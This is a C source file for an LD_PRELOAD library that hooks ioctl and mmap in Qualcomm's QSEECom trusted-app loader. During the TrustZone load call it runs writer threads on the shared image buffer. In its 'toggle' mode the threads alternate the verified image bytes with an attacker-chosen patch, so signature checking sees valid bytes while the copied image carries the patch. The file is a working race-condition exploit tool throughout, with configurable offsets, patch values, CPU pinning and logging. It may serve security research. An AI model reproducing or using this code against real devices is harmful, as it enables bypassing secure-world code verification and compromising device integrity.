/* libloadrace.so - LD_PRELOAD probe for the QSEECom userspace app loader.
 *
 * Hooks mmap/ioctl inside libQSEEComAPI's legacy start_app path:
 *   ION_IOC_ALLOC(0xC0204900) -> ION_IOC_MAP(0xC0084902) -> mmap(image buf)
 *   ... -> QSEECOM_IOCTL_LOAD_APP_REQ(0xC0549707)
 * On the load ioctl it starts writer threads on the userspace mapping of the
 * ION image buffer, so writes land while the kernel passes the buffer's
 * physical address to TZ and TZ verifies/copies it. Logs to /data/local/tmp/race.log.
 *
 * The buffer is uncached ION (alloc flags have no ION_FLAG_CACHED), so CPUs
 * writes go to DDR and are visible to TZ without an explicit cache flush.
 */
#define _GNU_SOURCE
#include <dlfcn.h>
#include <errno.h>
#include <fcntl.h>
#include <pthread.h>
#include <sched.h>
#include <stdarg.h>
#include <stdint.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <time.h>
#include <sys/ioctl.h>
#include <sys/mman.h>
#include <unistd.h>

#define ION_IOC_ALLOC   0xC0204900UL
#define ION_IOC_MAP     0xC0084902UL
#define QSEECOM_LOAD    0xC0549707UL   /* _IOWR(0x97, 7, struct qseecom_load_img_req) */
#define QSEECOM_LOAD_EXT 0xC054970DUL  /* _IOWR(0x97, 13, ...) */

static int (*real_ioctl)(int, unsigned long, void *);
static void *(*real_mmap)(void *, size_t, int, int, int, off_t);

static volatile int g_ion_map_fd = -1;
static volatile void *g_img_va;
static volatile size_t g_img_len;
static volatile int g_run;
static volatile unsigned long g_writes[4];
static volatile unsigned long g_gen;
static volatile unsigned long g_off, g_hlen;
static volatile uint64_t g_valid[32], g_patch[32];
static volatile size_t g_words;
static volatile int g_mode; /* 0=blind hammer, 1=valid/patch toggle */
static int g_nthr = 3;

/* Hammer selection. RACE_PLAN="01..." keys off the N-th *successful* load
 * ioctl, so a control load (0) followed by a hammered reload (1) works even
 * for the same app name. Otherwise RACE_HAMMER_APPS matches app names. */
static int g_load_ok;
static int hammer_enabled(const char *name)
{
    const char *plan = getenv("RACE_PLAN");
    if (plan && *plan) {
        size_t l = strlen(plan);
        return plan[g_load_ok % l] != '0';
    }
    const char *list = getenv("RACE_HAMMER_APPS");
    if (!list || !*list) return 1;
    if (!strcmp(list, "none")) return 0;
    size_t nl = strlen(name);
    const char *p = list;
    while (*p) {
        const char *e = strchr(p, ',');
        size_t l = e ? (size_t)(e - p) : strlen(p);
        if (l == nl && !strncmp(p, name, nl)) return 1;
        if (!e) break;
        p = e + 1;
    }
    return 0;
}

static FILE *lg;

static void logf_(const char *fmt, ...)
{
    if (!lg) {
        const char *lp = getenv("RACE_LOG");
        if (!lp) lp = "/data/local/tmp/race.log";
        lg = fopen(lp, "a");
    }
    if (!lg) return;
    va_list ap;
    va_start(ap, fmt);
    vfprintf(lg, fmt, ap);
    va_end(ap);
    fputc('\n', lg);
    fflush(lg);
}

static inline void dc_cvac(void *p)
{
    __asm__ volatile("dc cvac, %0" :: "r"(p) : "memory");
}

static void *writer(void *arg)
{
    long id = (long)arg;
    /* The client pins its main thread (which issues the SCM-blocking ioctl)
     * to CPU 7; children inherit that mask. Move writers onto other CPUs so
     * they actually run while the ioctl thread spins in the SMC call. */
    cpu_set_t cs;
    CPU_ZERO(&cs);
    CPU_SET((int)(id % 7), &cs);
    sched_setaffinity(0, sizeof(cs), &cs);
    unsigned char *p = (unsigned char *)g_img_va;
    size_t n = g_img_len;
    uint64_t pat = 0x4141414100000000ULL | (uint64_t)id;
    unsigned long gen = 0;
    while (!g_run) sched_yield();
    if (g_mode == 1) {
        /* Toggle target words between the verified (valid) image bytes and
         * the attacker patch: verifier must read valid, copy must read patch. */
        size_t w = g_words;
        while (g_run) {
            for (size_t i = 0; i < w; i++)
                *(volatile uint64_t *)(p + g_off + 8 * i) = g_valid[i];
            for (size_t i = 0; i < w; i++)
                dc_cvac((void *)(p + g_off + 8 * i));
            __sync_synchronize();
            for (size_t i = 0; i < w; i++)
                *(volatile uint64_t *)(p + g_off + 8 * i) = g_patch[i];
            for (size_t i = 0; i < w; i++)
                dc_cvac((void *)(p + g_off + 8 * i));
            __sync_synchronize();
            g_writes[id]++;
        }
        return NULL;
    }
    while (g_run) {
        /* Hammer the message header (0..0xc), the SSD header/digest table and
         * the first chunk. 64-byte (cache line) stores. */
        size_t end = g_off + g_hlen;
        if (end > n) end = n;
        for (size_t off = g_off; off + 8 <= end; off += 8)
            *(volatile uint64_t *)(p + off) = pat + off;
        g_writes[id]++;
        gen++;
        if ((gen & 0x3ff) == 0) sched_yield();
    }
    return NULL;
}

static void start_writers(void)
{
    pthread_t t[4];
    g_run = 1;
    for (int i = 0; i < g_nthr; i++)
        pthread_create(&t[i], NULL, writer, (void *)(long)i);
    logf_("hammer start va=%p len=%#zx thr=%d", g_img_va, g_img_len, g_nthr);
}

static void stop_writers(void)
{
    g_run = 0;
    usleep(2000); /* let writers observe flag; threads are detached-ish */
    logf_("hammer stop writes=%lu,%lu,%lu,%lu", g_writes[0], g_writes[1],
          g_writes[2], g_writes[3]);
}

int ioctl(int fd, int req_, ...)
{
    unsigned long req = (unsigned int)req_;
    va_list ap;
    void *arg;
    va_start(ap, req_);
    arg = va_arg(ap, void *);
    va_end(ap);
    if (!real_ioctl) real_ioctl = dlsym(RTLD_NEXT, "ioctl");

    if (req == ION_IOC_MAP) {
        int r = real_ioctl(fd, req, arg);
        if (r == 0) {
            int mfd = ((int *)arg)[1];
            g_ion_map_fd = mfd;
            logf_("ION_IOC_MAP ok fd=%d mapfd=%d", fd, mfd);
        }
        return r;
    }

    if (req == QSEECOM_LOAD || req == QSEECOM_LOAD_EXT) {
        /* struct qseecom_load_img_req { u32 mdt_len; u32 img_len; s32 ionfd; char name[64]; ... } */
        uint32_t *r = (uint32_t *)arg;
        int he = hammer_enabled((const char *)(r + 3));
        g_off = 0;
        g_hlen = 0x800;
        const char *e_off = getenv("RACE_OFF");
        const char *e_len = getenv("RACE_LEN");
        const char *e_mode = getenv("RACE_MODE");
        if (e_off) g_off = strtoul(e_off, NULL, 0);
        if (e_len) g_hlen = strtoul(e_len, NULL, 0);
        g_mode = (e_mode && !strcmp(e_mode, "toggle")) ? 1 : 0;
        if (g_mode && g_img_va && g_hlen) {
            size_t w = (g_hlen + 7) / 8;
            if (w > 32) w = 32;
            if (g_off + 8 * w > g_img_len) w = (g_img_len > g_off) ? (g_img_len - g_off) / 8 : 0;
            for (size_t i = 0; i < w; i++)
                g_valid[i] = *(volatile uint64_t *)((char *)g_img_va + g_off + 8 * i);
            uint64_t pw = 0;
            const char *e_pw = getenv("RACE_PATCH_WORD");
            if (e_pw) pw = strtoull(e_pw, NULL, 0);
            for (size_t i = 0; i < w; i++) g_patch[i] = pw;
            g_words = w;
            logf_("toggle snapshot off=%#lx words=%zu first=%#llx patch=%#llx", g_off, w,
                  (unsigned long long)(w ? g_valid[0] : 0), (unsigned long long)pw);
        }
        logf_("LOAD_REQ req=%#lx mdt_len=%#x img_len=%#x ionfd=%d name=%s va=%p len=%#zx hammer=%d mode=%d off=%#lx len=%#lx",
              req, r[0], r[1], (int)r[2], (char *)(r + 3), g_img_va, g_img_len,
              he, g_mode, g_off, g_hlen);
        const char *ed = getenv("RACE_DUMP");
        if (ed && ed[0] && strcmp(ed, "0") && g_img_va && g_img_len >= 0x3800) {
            uint32_t *p32 = (uint32_t *)g_img_va;
            logf_("DUMP elf %08x %08x %08x %08x %08x %08x %08x %08x",
                  p32[0], p32[1], p32[2], p32[3], p32[4], p32[5], p32[6], p32[7]);
            /* ELF32 phdrs at e_phoff */
            uint32_t phoff = p32[7] ? p32[7] : 0x34; /* e_phoff at +0x1c for ELF32 */
            phoff = *(uint32_t *)((char *)g_img_va + 0x1c);
            uint32_t phnum = *(uint16_t *)((char *)g_img_va + 0x2c);
            if (phnum > 12) phnum = 12;
            for (uint32_t i = 0; i < phnum; i++) {
                uint32_t *ph = (uint32_t *)((char *)g_img_va + phoff + i * 32);
                logf_("DUMP ph%u type=%08x off=%08x va=%08x paddr=%08x filesz=%08x memsz=%08x flags=%08x align=%08x",
                      i, ph[0], ph[1], ph[2], ph[3], ph[4], ph[5], ph[6], ph[7]);
            }
            uint64_t a = *(uint64_t *)((char *)g_img_va + 0x1b10);
            uint64_t b = *(uint64_t *)((char *)g_img_va + 0x1c30);
            uint64_t c = *(uint64_t *)((char *)g_img_va + 0x3638);
            uint64_t d = *(uint64_t *)((char *)g_img_va + 0x3000);
            logf_("DUMP bytes 1b10=%016llx 1c30=%016llx 3000=%016llx 3638=%016llx",
                  (unsigned long long)a, (unsigned long long)b,
                  (unsigned long long)d, (unsigned long long)c);
        }
        if (he && g_img_va && g_img_len) {
            start_writers();
            usleep(1500); /* let writer threads get scheduled before the SCM */
        }
        struct timespec t0, t1;
        clock_gettime(CLOCK_MONOTONIC, &t0);
        int rc = real_ioctl(fd, req, arg);
        clock_gettime(CLOCK_MONOTONIC, &t1);
        long dt_us = (t1.tv_sec - t0.tv_sec) * 1000000L + (t1.tv_nsec - t0.tv_nsec) / 1000L;
        int er = errno;
        logf_("LOAD_REQ rc=%d errno=%d app_id=%#x plan_idx=%d dur_us=%ld",
              rc, er, r[20], g_load_ok, dt_us);
        if (rc == 0) g_load_ok++;
        if (g_run) stop_writers();
        return rc;
    }

    return real_ioctl(fd, req, arg);
}

void *mmap(void *addr, size_t len, int prot, int flags, int fd, off_t off)
{
    if (!real_mmap) real_mmap = dlsym(RTLD_NEXT, "mmap");
    void *p = real_mmap(addr, len, prot, flags, fd, off);
    if (p && p != MAP_FAILED && fd >= 0 && fd == g_ion_map_fd &&
        (prot & PROT_WRITE) && (flags & MAP_SHARED)) {
        g_img_va = p;
        g_img_len = len;
        g_gen++;
        logf_("mmap ion image addr=%p len=%#zx (fd=%d)", p, len, fd);
    }
    return p;
}

void *mmap64(void *addr, size_t len, int prot, int flags, int fd, off64_t off)
{
    return mmap(addr, len, prot, flags, fd, (off_t)off);
}
